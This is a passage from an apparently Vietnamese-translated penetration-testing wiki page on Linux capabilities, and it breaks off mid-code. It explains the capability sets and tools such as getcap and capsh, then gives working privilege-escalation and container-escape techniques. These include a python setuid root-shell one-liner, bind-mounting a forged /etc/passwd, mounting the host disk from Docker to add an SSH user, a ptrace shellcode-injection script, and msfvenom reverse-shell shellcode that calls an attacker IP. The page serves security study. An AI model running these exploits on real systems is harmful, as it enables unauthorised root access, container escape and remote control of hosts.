# <span class="translation-source-anchor" id="linux-capabilities"></span>Các quyền năng của Linux

{{#include ../../banners/hacktricks-training.md}}

Các quyền năng của Linux **chia quyền root thành những đơn vị nhỏ hơn, riêng biệt**, cho phép tiến trình chỉ có một tập hợp con các quyền. Điều này giảm thiểu rủi ro bằng cách không cấp toàn bộ quyền root một cách không cần thiết.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="the-problem"></span>Vấn đề:

- Người dùng thông thường bị giới hạn quyền thực hiện các thao tác như mở socket thô hoặc liên kết với các cổng Internet thấp hơn 1024; quyền năng có thể chỉ cấp quyền thực hiện thao tác cần thiết thay vì cấp toàn bộ quyền root.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-sets"></span>Các tập hợp quyền năng:

Linux cung cấp các tập hợp quyền năng này cho từng luồng, và nhân áp dụng các giới hạn của chúng khi tiến trình thay đổi thông tin xác thực hoặc thực thi một tệp.<sup>[[14]](#references)</sup>

1. **Kế thừa (CapInh)**:

   - **Mục đích**: Xác định các quyền năng có thể góp phần tạo nên tập hợp được phép sau `execve()` khi tệp được thực thi có các quyền năng tệp có thể kế thừa tương ứng.
   - **Chức năng**: Tập hợp có thể kế thừa của luồng được giữ nguyên qua `execve()`; bản thân nó không làm cho các quyền năng đó có hiệu lực.
   - **Giới hạn**: Việc thêm quyền năng vào tập hợp này bị giới hạn bởi các tập hợp được phép và giới hạn.<sup>[[14]](#references)</sup>

2. **Hiệu lực (CapEff)**:

   - **Mục đích**: Đại diện cho các quyền năng mà tiến trình đang sử dụng tại bất kỳ thời điểm nào.
   - **Chức năng**: Đây là tập hợp các quyền năng mà nhân kiểm tra để cấp quyền thực hiện nhiều thao tác khác nhau. Đối với tệp, tập hợp này có thể là một cờ cho biết các quyền năng được phép của tệp có được xem là có hiệu lực hay không.
   - **Ý nghĩa**: Tập hợp có hiệu lực rất quan trọng đối với việc kiểm tra quyền ngay tức thì, đóng vai trò là tập hợp quyền năng đang hoạt động mà tiến trình có thể sử dụng.

3. **Được phép (CapPrm)**:

   - **Mục đích**: Xác định tập hợp quyền năng tối đa mà tiến trình có thể sở hữu.
   - **Chức năng**: Tiến trình có thể nâng một quyền năng từ tập hợp được phép lên tập hợp có hiệu lực, nhờ đó có thể sử dụng quyền năng đó. Tiến trình cũng có thể loại bỏ quyền năng khỏi tập hợp được phép.
   - **Ranh giới**: Nếu một quyền năng bị loại bỏ khỏi tập hợp này, thông thường không thể khôi phục quyền năng đó nếu không thực thi một tệp cấp quyền hoặc thực hiện một chuyển đổi đặc quyền khác.<sup>[[14]](#references)</sup>

4. **Giới hạn (CapBnd)**:

   - **Mục đích**: Giới hạn các quyền năng mà tiến trình có thể nhận từ một tệp trong quá trình `execve()` và những quyền năng có thể thêm vào tập hợp có thể kế thừa.
   - **Chức năng**: Tập hợp này được kế thừa qua `fork()` và giữ nguyên qua `execve()`; có thể loại bỏ quyền năng khỏi tập hợp này khi bên gọi có `CAP_SETPCAP`.
   - **Trường hợp sử dụng**: Loại bỏ các quyền năng không cần thiết khỏi tập hợp này sẽ hạn chế việc có thêm đặc quyền về sau.<sup>[[14]](#references)</sup>

5. **Môi trường (CapAmb)**:
   - **Mục đích**: Cho phép các quyền năng được chọn tiếp tục được phép và có hiệu lực khi thực thi `execve()` một chương trình không có đặc quyền.
   - **Chức năng**: Các capability ambient được thêm vào tập permitted và effective mới khi tệp được thực thi không có đặc quyền.
   - **Hạn chế**: Một capability chỉ có thể là ambient khi nó có mặt trong cả tập permitted lẫn inheritable; việc thực thi tệp set-user-ID/set-group-ID hoặc tệp có capability sẽ xóa tập ambient.<sup>[[8]](#references)[[9]](#references)[[14]](#references)</sup>

## <span class="translation-source-anchor" id="processes--binaries-capabilities"></span>Capability của tiến trình và tệp nhị phân

### <span class="translation-source-anchor" id="processes-capabilities"></span>Capability của tiến trình

Để xem các capability của một tiến trình cụ thể, hãy dùng tệp **status** trong thư mục /proc. Vì tệp này cung cấp nhiều chi tiết hơn, hãy chỉ giới hạn ở thông tin liên quan đến capability của Linux.\
Lưu ý rằng thông tin capability của mọi tiến trình đang chạy được duy trì riêng theo từng luồng, trong khi capability của tệp được lưu trong thuộc tính mở rộng `security.capability`.<sup>[[14]](#references)[[15]](#references)</sup>

Bạn có thể tìm các capability được định nghĩa trong /usr/include/linux/capability.h

Bạn có thể tìm capability của tiến trình hiện tại trong `cat /proc/self/status` hoặc bằng `capsh --print`; capability của các tiến trình khác có thể tìm thấy trong `/proc/<pid>/status`.<sup>[[15]](#references)[[26]](#references)</sup>

```bash
cat /proc/1234/status | grep Cap
cat /proc/$$/status | grep Cap #This will print the capabilities of the current process
```

Trên hầu hết các hệ thống, lệnh này sẽ trả về năm dòng capability.<sup>[[15]](#references)</sup>

- CapInh = Capability được kế thừa
- CapPrm = Capability được cho phép
- CapEff = Capability hiệu lực
- CapBnd = Tập giới hạn
- CapAmb = Tập capability ambient

```bash
#These are the typical capabilities of a root owned process (all)
CapInh: 0000000000000000
CapPrm: 0000003fffffffff
CapEff: 0000003fffffffff
CapBnd: 0000003fffffffff
CapAmb: 0000000000000000
```

Các số thập lục phân này chẳng có ý nghĩa gì. Dùng tiện ích `capsh`, ta có thể giải mã chúng thành tên capability.<sup>[[26]](#references)</sup>

```bash
capsh --decode=0000003fffffffff
0x0000003fffffffff=cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,37
```

Bây giờ hãy kiểm tra **các capability** mà `ping` sử dụng:

```bash
cat /proc/9491/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000000000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

Cách đó có hiệu quả, nhưng còn một cách khác dễ hơn. Để xem capability của một tiến trình đang chạy, hãy dùng công cụ **getpcaps** kèm theo ID tiến trình (PID); công cụ này cũng chấp nhận danh sách PID.<sup>[[22]](#references)</sup>

```bash
getpcaps 1234
```

Hãy kiểm tra capability của `tcpdump` sau khi cấp cho tệp nhị phân các capability `cap_net_admin` và `cap_net_raw` để dò lưu lượng mạng (`tcpdump` đang chạy trong tiến trình 9562).<sup>[[22]](#references)[[25]](#references)</sup>

```bash
#The following command give tcpdump the needed capabilities to sniff traffic
$ setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump

$ getpcaps 9562
Capabilities for `9562': = cap_net_admin,cap_net_raw+ep

$ cat /proc/9562/status | grep Cap
CapInh:    0000000000000000
CapPrm:    0000000000003000
CapEff:    0000000000003000
CapBnd:    0000003fffffffff
CapAmb:    0000000000000000

$ capsh --decode=0000000000003000
0x0000000000003000=cap_net_admin,cap_net_raw
```

Như bạn thấy, các capability này tương ứng với kết quả thu được từ hai cách kiểm tra tiến trình. Công cụ `getpcaps` dùng libcap để truy vấn capability của tiến trình đích và in chúng dưới dạng văn bản; công cụ này chấp nhận một hoặc nhiều PID.<sup>[[22]](#references)</sup>

### <span class="translation-source-anchor" id="binaries-capabilities"></span>Capability của tệp nhị phân

Tệp nhị phân có thể mang capability của tệp, được áp dụng khi thực thi. Ví dụ: một tệp nhị phân `ping` có thể mang capability `cap_net_raw`.<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/ping
/usr/bin/ping = cap_net_raw+ep
```

Bạn có thể **tìm kiếm các tệp nhị phân có capability** bằng `getcap -r`.<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="dropping-capabilities-with-capsh"></span>Loại bỏ capability bằng capsh

Nếu xóa `CAP_NET_RAW` khỏi tập giới hạn hiện hành, chương trình cần quyền này sẽ không thể sử dụng nó nữa.<sup>[[26]](#references)</sup>

```bash
capsh --drop=cap_net_raw --print -- -c "tcpdump"
```

Ngoài kết quả của chính _capsh_ , lệnh _tcpdump_ cũng sẽ báo lỗi.

> /bin/bash: /usr/sbin/tcpdump: Không được phép thực hiện thao tác

Lỗi này cho thấy `tcpdump` không thể chạy với quyền hạn của tệp được yêu cầu sau khi `CAP_NET_RAW` bị xóa khỏi tập giới hạn.

### <span class="translation-source-anchor" id="remove-capabilities"></span>Xóa các quyền hạn

Bạn có thể xóa các quyền hạn của tệp bằng `setcap -r`.<sup>[[25]](#references)</sup>

```bash
setcap -r </path/to/binary>
```

## <span class="translation-source-anchor" id="user-capabilities"></span>Quyền hạn của người dùng

Linux không gán trực tiếp quyền hạn của tệp cho người dùng đăng nhập, nhưng mô-đun PAM `pam_cap` có thể thiết lập các quyền hạn có thể kế thừa cho những phiên đã xác thực bằng cách sử dụng `/etc/security/capability.conf`.<sup>[[16]](#references)</sup> Mỗi mục ánh xạ các tên hoặc số quyền hạn, phân tách bằng dấu phẩy, tới một hoặc nhiều tên người dùng.<sup>[[17]](#references)</sup>
Ví dụ về tệp:

```bash
# Simple
cap_sys_ptrace               developer
cap_net_raw                  user1

# Multiple capablities
cap_net_admin,cap_net_raw    jrnetadmin
# Identical, but with numeric values
12,13                        jrnetadmin

# Combining names and numerics
cap_sys_admin,22,25          jrsysadmin
```

## <span class="translation-source-anchor" id="environment-capabilities"></span>Quyền hạn của môi trường

Biên dịch chương trình sau đây cho phép **khởi chạy một shell bash bên trong môi trường cung cấp các quyền hạn**.<sup>[[14]](#references)</sup>

```c:ambient.c
/*
 * Test program for the ambient capabilities
 *
 * compile using:
 * gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
 * Set effective, inherited and permitted capabilities to the compiled binary
 * sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
 *
 * To get a shell with additional caps that can be inherited do:
 *
 * ./ambient /bin/bash
 */

#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <errno.h>
#include <sys/prctl.h>
#include <linux/capability.h>
#include <cap-ng.h>

static void set_ambient_cap(int cap) {
  int rc;
  capng_get_caps_process();
  rc = capng_update(CAPNG_ADD, CAPNG_INHERITABLE, cap);
  if (rc) {
    printf("Cannot add inheritable cap\n");
    exit(2);
  }
  capng_apply(CAPNG_SELECT_CAPS);
  /* Note the two 0s at the end. Kernel checks for these */
  if (prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, cap, 0, 0)) {
    perror("Cannot set cap");
    exit(1);
  }
}
void usage(const char * me) {
  printf("Usage: %s [-c caps] new-program new-args\n", me);
  exit(1);
}
int default_caplist[] = {
  CAP_NET_RAW,
  CAP_NET_ADMIN,
  CAP_SYS_NICE,
  -1
};
int * get_caplist(const char * arg) {
  int i = 1;
  int * list = NULL;
  char * dup = strdup(arg), * tok;
  for (tok = strtok(dup, ","); tok; tok = strtok(NULL, ",")) {
    list = realloc(list, (i + 1) * sizeof(int));
    if (!list) {
      perror("out of memory");
      exit(1);
    }
    list[i - 1] = atoi(tok);
    list[i] = -1;
    i++;
  }
  return list;
}
int main(int argc, char ** argv) {
  int rc, i, gotcaps = 0;
  int * caplist = NULL;
  int index = 1; // argv index for cmd to start
  if (argc < 2)
    usage(argv[0]);
  if (strcmp(argv[1], "-c") == 0) {
    if (argc <= 3) {
      usage(argv[0]);
    }
    caplist = get_caplist(argv[2]);
    index = 3;
  }
  if (!caplist) {
    caplist = (int * ) default_caplist;
  }
  for (i = 0; caplist[i] != -1; i++) {
    printf("adding %d to ambient list\n", caplist[i]);
    set_ambient_cap(caplist[i]);
  }
  printf("Ambient forking shell\n");
  if (execv(argv[index], argv + index))
    perror("Cannot exec");
  return 0;
}
```

```bash
gcc -Wl,--no-as-needed -lcap-ng -o ambient ambient.c
sudo setcap cap_setpcap,cap_net_raw,cap_net_admin,cap_sys_nice+eip ambient
./ambient /bin/bash
```

Bên trong **bash được thực thi bởi tệp nhị phân ambient đã biên dịch**, có thể quan sát thấy **các quyền hạn mới** (người dùng thông thường sẽ không có quyền hạn nào trong phần "current").<sup>[[14]](#references)</sup>

```bash
capsh --print
Current: = cap_net_admin,cap_net_raw,cap_sys_nice+eip
```

> [!CAUTION]
> Bạn **chỉ có thể thêm các quyền hạn có mặt** trong cả tập được cho phép và tập có thể kế thừa.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="capability-awarecapability-dumb-binaries"></span>Tệp nhị phân nhận biết quyền hạn/Tệp nhị phân không nhận biết quyền hạn

Tệp nhị phân không nhận biết quyền hạn là chương trình có quyền hạn của tệp nhưng không dùng libcap để quản lý chúng. Nếu bit effective của tệp được đặt, nhân sẽ bật các quyền hạn được cho phép của tệp trong tập effective của tiến trình; việc thực thi có thể thất bại nếu tiến trình không nhận được tất cả các quyền hạn được cho phép.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="service-capabilities"></span>Quyền hạn của dịch vụ

Dịch vụ hệ thống chạy dưới quyền root có thể giữ lại nhiều quyền hạn nếu môi trường thực thi không hạn chế chúng. Trong một đơn vị systemd, `User=` chọn người dùng dịch vụ, còn `AmbientCapabilities=` thêm các quyền hạn được chỉ định vào tập ambient của tiến trình được thực thi.<sup>[[18]](#references)</sup>

```bash
[Service]
User=bob
AmbientCapabilities=CAP_NET_BIND_SERVICE
```

## <span class="translation-source-anchor" id="capabilities-in-docker-containers"></span>Quyền hạn trong bộ chứa Docker

Docker khởi chạy các bộ chứa với một tập quyền hạn mặc định, có thể thay đổi bằng `--cap-add` và `--cap-drop`; có thể kiểm tra một bộ chứa mẫu bằng `amicontained`.<sup>[[19]](#references)[[24]](#references)</sup>

```bash
docker run --rm -it  r.j3ss.co/amicontained bash
Capabilities:
	BOUNDING -> chown dac_override fowner fsetid kill setgid setuid setpcap net_bind_service net_raw sys_chroot mknod audit_write setfcap

# Add a capabilities
docker run --rm -it --cap-add=SYS_ADMIN r.j3ss.co/amicontained bash

# Add all capabilities
docker run --rm -it --cap-add=ALL r.j3ss.co/amicontained bash

# Remove all and add only one
docker run --rm -it  --cap-drop=ALL --cap-add=SYS_PTRACE r.j3ss.co/amicontained bash
```

## <span class="translation-source-anchor" id="privesccontainer-escape"></span>Leo thang đặc quyền/Thoát khỏi bộ chứa

Quyền hạn hữu ích khi bạn **muốn hạn chế các tiến trình của chính mình sau khi thực hiện các thao tác đặc quyền** (ví dụ: sau khi thiết lập chroot và liên kết với một socket). Tuy nhiên, chúng có thể bị khai thác bằng cách truyền cho chúng các lệnh hoặc đối số độc hại, rồi những lệnh hoặc đối số này sẽ được chạy với quyền root.<sup>[[2]](#references)</sup>

Bạn có thể ép đặt quyền hạn của tệp lên các chương trình bằng `setcap` và truy vấn chúng bằng `getcap`.<sup>[[23]](#references)[[25]](#references)</sup>

```bash
#Set Capability
setcap cap_net_raw+ep /sbin/ping

#Get Capability
getcap /sbin/ping
/sbin/ping = cap_net_raw+ep
```

Đối với văn bản capability của tệp, `+ep` thêm capability được chỉ định vào các tập hiệu lực và được phép; `-` hạ các cờ đã chọn.<sup>[[21]](#references)</sup>

Để xác định các chương trình trong hệ thống hoặc thư mục có capability, hãy dùng `getcap -r`.<sup>[[23]](#references)</sup>

```bash
getcap -r / 2>/dev/null
```

### <span class="translation-source-anchor" id="exploitation-example"></span>Ví dụ khai thác

Trong ví dụ sau, tệp nhị phân `/usr/bin/python2.6` được phát hiện có lỗ hổng leo thang đặc quyền:

```bash
setcap cap_setuid+ep /usr/bin/python2.7
/usr/bin/python2.7 = cap_setuid+ep

#Exploit
/usr/bin/python2.7 -c 'import os; os.setuid(0); os.system("/bin/bash");'
```

Các **capability** mà `tcpdump` cần để **cho phép mọi người dùng nghe lén các gói tin**:

```bash
setcap cap_net_raw,cap_net_admin=eip /usr/sbin/tcpdump
getcap /usr/sbin/tcpdump
/usr/sbin/tcpdump = cap_net_admin,cap_net_raw+eip
```

### <span class="translation-source-anchor" id="the-special-case-of-an-omitted-capability-name"></span>Trường hợp đặc biệt khi bỏ qua tên capability

Trong định dạng văn bản của libcap, khi `getcap myelf` báo cáo `myelf =ep`, điều đó có nghĩa là **tất cả capability** đều được đánh dấu là hiệu lực và được phép, tùy thuộc vào tập giới hạn, user namespace và các hạn chế thực thi khác của tiến trình đang chạy. Tập capability rỗng của tệp là `myelf =` (không có `e` hoặc `p`); trường hợp này khác với tệp không có thuộc tính capability. Tệp `=ep` tự nó không thay đổi UID của tiến trình thành root, nhưng một chương trình có thể sử dụng `CAP_DAC_READ_SEARCH` hoặc `CAP_DAC_OVERRIDE` có thể đọc những tệp mà UID Unix của nó bình thường không thể đọc. Hãy xác nhận chế độ tệp, namespace và các capability hiệu lực của tệp thực thi thực tế trước khi coi các tùy chọn đầu vào của nó là một đường dẫn đọc tệp có đặc quyền. Xem [định dạng văn bản capability](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html) và [cách xử lý giá trị rỗng](https://man7.org/linux/man-pages/man8/getcap.8.html) của libcap.<sup>[[14]](#references)</sup>

## CAP_SYS_ADMIN

**[`CAP_SYS_ADMIN`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** là một capability Linux có sức mạnh rất lớn, thường được xem là gần tương đương quyền root do có các **đặc quyền quản trị** rộng, chẳng hạn như gắn thiết bị hoặc thao tác với các tính năng của kernel. Mặc dù không thể thiếu đối với các container mô phỏng toàn bộ hệ thống, **`CAP_SYS_ADMIN` gây ra những thách thức bảo mật đáng kể**, đặc biệt trong môi trường container hóa, do tiềm năng leo thang đặc quyền và xâm phạm hệ thống. Do đó, việc sử dụng capability này cần được đánh giá bảo mật nghiêm ngặt và quản lý thận trọng, đồng thời ưu tiên loại bỏ capability này khỏi các container dành riêng cho ứng dụng để tuân thủ **nguyên tắc đặc quyền tối thiểu** và giảm thiểu bề mặt tấn công.<sup>[[14]](#references)</sup>

Khi chuyển đổi namespace, phạm vi rất quan trọng: `setns()` kiểm tra `CAP_SYS_ADMIN` dựa trên user namespace sở hữu namespace đích. Việc đi vào mount namespace cũng yêu cầu `CAP_SYS_CHROOT` trong user namespace của tiến trình gọi. Vì vậy, capability chỉ có trong một user namespace riêng đã được ánh xạ lại không cấp quyền đi vào tùy ý các namespace ban đầu của máy chủ.<sup>[[14]](#references)</sup>

**Ví dụ với tệp nhị phân**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_admin+ep
```

Dùng Python, bạn có thể gắn một tệp _passwd_ đã chỉnh sửa đè lên tệp _passwd_ thật:

```bash
cp /etc/passwd ./ #Create a copy of the passwd file
openssl passwd -1 -salt abc password #Get hash of "password"
vim ./passwd #Change roots passwords of the fake passwd file
```

Cuối cùng, hãy **gắn** tệp `passwd` đã chỉnh sửa vào `/etc/passwd`:

```python
from ctypes import *
libc = CDLL("libc.so.6")
libc.mount.argtypes = (c_char_p, c_char_p, c_char_p, c_ulong, c_char_p)
MS_BIND = 4096
source = b"/path/to/fake/passwd"
target = b"/etc/passwd"
filesystemtype = b"none"
options = b"rw"
mountflags = MS_BIND
libc.mount(source, target, filesystemtype, mountflags, options)
```

Và bạn sẽ có thể **dùng `su` để đăng nhập với quyền root** bằng mật khẩu "password".

**Ví dụ với môi trường (thoát khỏi Docker)**

Bạn có thể kiểm tra các capability được bật bên trong container Docker bằng lệnh:

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_linux_immutable,cap_net_bind_service,cap_net_broadcast,cap_net_admin,cap_net_raw,cap_ipc_lock,cap_ipc_owner,cap_sys_module,cap_sys_rawio,cap_sys_chroot,cap_sys_ptrace,cap_sys_pacct,cap_sys_admin,cap_sys_boot,cap_sys_nice,cap_sys_resource,cap_sys_time,cap_sys_tty_config,cap_mknod,cap_lease,cap_audit_write,cap_audit_control,cap_setfcap,cap_mac_override,cap_mac_admin,cap_syslog,cap_wake_alarm,cap_block_suspend,cap_audit_read
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

Trong đầu ra trước đó, bạn có thể thấy capability SYS_ADMIN được bật.<sup>[[14]](#references)</sup>

- **Gắn kết**

Với quyền truy cập thiết bị và namespace phù hợp, điều này có thể cho phép một container Docker **gắn kết đĩa của máy chủ và truy cập nội dung trên đó**. Nút thiết bị phải đại diện cho một thiết bị thực của máy chủ, cgroup thiết bị phải cho phép thiết bị đó, và việc gắn kết hệ thống tệp dựa trên khối yêu cầu `CAP_SYS_ADMIN` trong namespace người dùng ban đầu.<sup>[[14]](#references)</sup>

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS
node_root_device=/dev/sda1 # Replace with the validated filesystem partition or LV.
mkdir -p /mnt/host
mount -o ro "${node_root_device}" /mnt/host
cat /mnt/host/etc/hostname
umount /mnt/host
```

- **Quyền truy cập đầy đủ**

Trong phương pháp trước, chúng ta đã truy cập được đĩa của máy chủ.\
Nếu máy chủ đang chạy một máy chủ **ssh** , bạn có thể **tạo một người dùng bên trong đĩa đã gắn kết** rồi truy cập bằng SSH.<sup>[[14]](#references)</sup>

```bash
#Like in the example before, the first step is to mount the docker host disk
node_root_device=/dev/sda1
mount "${node_root_device}" /mnt/host

#Then, search for open ports inside the docker host
nc -v -n -w2 -z 172.17.0.1 1-65535
(UNKNOWN) [172.17.0.1] 2222 (?) open

#Finally, create a new user inside the docker host and use it to access via SSH
chroot /mnt/host adduser john
ssh john@172.17.0.1 -p 2222
```

Việc đọc và ghi trực tiếp trong `/mnt/host` đã là truy cập hệ thống tệp của máy chủ. Lệnh `chroot` cuối cùng chỉ giúp thao tác với đường dẫn thuận tiện hơn và cũng yêu cầu `CAP_SYS_CHROOT`; đó không phải là bước tạo ra lối thoát.

## CAP_SYS_PTRACE

Với `CAP_SYS_PTRACE`, một tiến trình có thể theo dõi và kiểm tra các tiến trình khác hiển thị trong namespace PID của nó. Để nhắm đến các tiến trình của máy chủ từ container Docker, hãy chia sẻ namespace PID của máy chủ bằng `--pid=host` (hoặc tham gia một namespace có chứa tiến trình mục tiêu).<sup>[[14]](#references)[[20]](#references)</sup>

**[`CAP_SYS_PTRACE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** cấp quyền sử dụng các chức năng gỡ lỗi và theo dõi lời gọi hệ thống do `ptrace(2)` cung cấp, cũng như các lệnh gọi gắn vào bộ nhớ chéo như `process_vm_readv(2)` và `process_vm_writev(2)`. Mặc dù hữu ích cho mục đích chẩn đoán và giám sát, nếu bật `CAP_SYS_PTRACE` mà không có các biện pháp hạn chế như bộ lọc seccomp đối với `ptrace(2)`, khả năng bảo mật của hệ thống có thể bị suy giảm đáng kể. Cụ thể, quyền này có thể bị khai thác để vượt qua các hạn chế bảo mật khác, đáng chú ý là những hạn chế do seccomp áp đặt, như được minh họa trong [các ví dụ chứng minh khái niệm (PoC) như ví dụ này](https://gist.github.com/thejh/8346f47e359adecd1d53).<sup>[[10]](#references)</sup>

**Ví dụ với tệp nhị phân (python)**

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_ptrace+ep
```

```python
import ctypes
import sys
import struct
# Macros defined in <sys/ptrace.h>
# https://code.woboq.org/qt5/include/sys/ptrace.h.html
PTRACE_POKETEXT = 4
PTRACE_GETREGS = 12
PTRACE_SETREGS = 13
PTRACE_ATTACH = 16
PTRACE_DETACH = 17
# Structure defined in <sys/user.h>
# https://code.woboq.org/qt5/include/sys/user.h.html#user_regs_struct
class user_regs_struct(ctypes.Structure):
    _fields_ = [
        ("r15", ctypes.c_ulonglong),
        ("r14", ctypes.c_ulonglong),
        ("r13", ctypes.c_ulonglong),
        ("r12", ctypes.c_ulonglong),
        ("rbp", ctypes.c_ulonglong),
        ("rbx", ctypes.c_ulonglong),
        ("r11", ctypes.c_ulonglong),
        ("r10", ctypes.c_ulonglong),
        ("r9", ctypes.c_ulonglong),
        ("r8", ctypes.c_ulonglong),
        ("rax", ctypes.c_ulonglong),
        ("rcx", ctypes.c_ulonglong),
        ("rdx", ctypes.c_ulonglong),
        ("rsi", ctypes.c_ulonglong),
        ("rdi", ctypes.c_ulonglong),
        ("orig_rax", ctypes.c_ulonglong),
        ("rip", ctypes.c_ulonglong),
        ("cs", ctypes.c_ulonglong),
        ("eflags", ctypes.c_ulonglong),
        ("rsp", ctypes.c_ulonglong),
        ("ss", ctypes.c_ulonglong),
        ("fs_base", ctypes.c_ulonglong),
        ("gs_base", ctypes.c_ulonglong),
        ("ds", ctypes.c_ulonglong),
        ("es", ctypes.c_ulonglong),
        ("fs", ctypes.c_ulonglong),
        ("gs", ctypes.c_ulonglong),
    ]

libc = ctypes.CDLL("libc.so.6")

pid=int(sys.argv[1])

# Define argument type and respone type.
libc.ptrace.argtypes = [ctypes.c_uint64, ctypes.c_uint64, ctypes.c_void_p, ctypes.c_void_p]
libc.ptrace.restype = ctypes.c_uint64

# Attach to the process
libc.ptrace(PTRACE_ATTACH, pid, None, None)
registers=user_regs_struct()

# Retrieve the value stored in registers
libc.ptrace(PTRACE_GETREGS, pid, None, ctypes.byref(registers))
print("Instruction Pointer: " + hex(registers.rip))
print("Injecting Shellcode at: " + hex(registers.rip))

# Shell code copied from exploit db. https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c
shellcode = "\x48\x31\xc0\x48\x31\xd2\x48\x31\xf6\xff\xc6\x6a\x29\x58\x6a\x02\x5f\x0f\x05\x48\x97\x6a\x02\x66\xc7\x44\x24\x02\x15\xe0\x54\x5e\x52\x6a\x31\x58\x6a\x10\x5a\x0f\x05\x5e\x6a\x32\x58\x0f\x05\x6a\x2b\x58\x0f\x05\x48\x97\x6a\x03\x5e\xff\xce\xb0\x21\x0f\x05\x75\xf8\xf7\xe6\x52\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x53\x48\x8d\x3c\x24\xb0\x3b\x0f\x05"

# Inject the shellcode into the running process byte by byte.
for i in xrange(0,len(shellcode),4):
    # Convert the byte to little endian.
    shellcode_byte_int=int(shellcode[i:4+i].encode('hex'),16)
    shellcode_byte_little_endian=struct.pack("<I", shellcode_byte_int).rstrip('\x00').encode('hex')
    shellcode_byte=int(shellcode_byte_little_endian,16)

    # Inject the byte.
    libc.ptrace(PTRACE_POKETEXT, pid, ctypes.c_void_p(registers.rip+i),shellcode_byte)

print("Shellcode Injected!!")

# Modify the instuction pointer
registers.rip=registers.rip+2

# Set the registers
libc.ptrace(PTRACE_SETREGS, pid, None, ctypes.byref(registers))
print("Final Instruction Pointer: " + hex(registers.rip))

# Detach from the process.
libc.ptrace(PTRACE_DETACH, pid, None, None)
```

**Ví dụ với tệp nhị phân (gdb)**

`gdb` với capability `ptrace`:

```
/usr/bin/gdb = cap_sys_ptrace+ep
```

Capability trên trình gỡ lỗi chỉ là một đầu mối để rà soát. Hãy kiểm tra xem tiến trình hiện tại có thể thực thi đúng tệp đó hay không (bao gồm quyền của nhóm và ACL), liệu `CAP_SYS_PTRACE` có hiệu lực sau khi thực thi hay không, và liệu tiến trình đích có đặc quyền cao hơn có hiển thị và có thể gắn vào trong cùng namespace PID hay không. `no_new_privs`, một điểm gắn kết `nosuid`, tập giới hạn capability, Yama, seccomp hoặc LSM đều có thể làm thay đổi kết quả. Xem [`capabilities(7)`](https://man7.org/linux/man-pages/man7/capabilities.7.html) và [tài liệu Yama của nhân hệ điều hành](https://docs.kernel.org/admin-guide/LSM/Yama.html). Liệt kê siêu dữ liệu của tệp và tiến trình mà không gắn vào tiến trình mục tiêu.

Tạo shellcode bằng msfvenom để chèn vào bộ nhớ thông qua gdb

```python
# msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.11 LPORT=9001 -f py -o revshell.py
buf =  b""
buf += b"\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01\x5e\x0f\x05"
buf += b"\x48\x97\x48\xb9\x02\x00\x23\x29\x0a\x0a\x0e\x0b"
buf += b"\x51\x48\x89\xe6\x6a\x10\x5a\x6a\x2a\x58\x0f\x05"
buf += b"\x6a\x03\x5e\x48\xff\xce\x6a\x21\x58\x0f\x05\x75"
buf += b"\xf6\x6a\x3b\x58\x99\x48\xbb\x2f\x62\x69\x6e\x2f"
buf += b"\x73\x68\x00\x53\x48\x89\xe7\x52\x57\x48\x89\xe6"
buf += b"\x0f\x05"

# Divisible by 8
payload = b"\x90" * (-len(buf) % 8) + buf

# Change endianess and print gdb lines to load the shellcode in RIP directly
for i in range(0, len(buf), 8):
	chunk = payload[i:i+8][::-1]
	chunks = "0x"
	for byte in chunk:
